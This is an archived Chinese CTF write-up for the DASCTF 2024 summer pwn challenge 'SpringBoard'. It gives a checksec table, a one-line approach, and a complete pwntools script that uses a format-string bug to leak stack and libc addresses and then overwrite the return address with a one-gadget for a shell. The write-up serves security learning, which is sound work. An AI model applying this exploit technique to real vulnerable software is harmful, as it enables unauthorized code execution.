---
title: DASCTF 2024暑期挑战赛 - SpringBoard
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/07/28/SpringBoard
published_at: '2024-07-28'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:3a2d6c86435d9c8ad05e1b0ff3cc4cfd51329dcc8450657873e665cb690627a2
---

> **原文标题**：DASCTF 2024暑期挑战赛 - SpringBoard
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/07/28/SpringBoard>
> **发布日期**：2024-07-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x64 |
| RELRO | Partial |
| Canary | off |
| NX | on |
| PIE | off |
| strip | no |
| libc | 2.23-0ubuntu11.3 |

## 解题思路

感谢 *N0wayBack* 的脚本用以复现

简单的格式化字符串，可以执行5次漏洞，直接把函数返回地址写成oneGadget就可以

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './SpringBoard'

def payload(lo:int):
    global sh
    if lo:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh)
    else:
        sh = remote('', 9999)
    libc = ELF('/home/Rocket/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc.so.6')

    # payload 1, leak libc and stack
    sh.sendlineafter(b'keyword', b'FLAG%6$pFLAG%9$p')
    sh.recvuntil(b'FLAG')
    stack = int(sh.recv(14), 16) - 0xd8
    success(GOLD_TEXT(f'Leak retStackAddr: {stack:#x}'))
    sh.recvuntil(b'FLAG')
    libcBase = int(sh.recv(14), 16) - 240 - libc.symbols['__libc_start_main']
    success(GOLD_TEXT(f'Leak libcBase: {libcBase:#x}'))

    # payload 2-5, write one gadget on ret addr
    oneGadget = 0xf1247
    ogg = libcBase + oneGadget
    sh.sendlineafter(b'keyword', f'%{stack & 0xffff}c%11$hn'.encode())
    sh.sendlineafter(b'keyword', f'%{ogg & 0xffff}c%37$hn'.encode())
    sh.sendlineafter(b'keyword', f'%{(stack + 2) & 0xffff}c%11$hn'.encode())
    sh.sendlineafter(b'keyword', f'%{(ogg >> 16) & 0xff}c%37$hhn'.encode())

    sh.clean()
    sh.interactive()
```

...

~~非预期秒了~~

![](./images/01.webp)
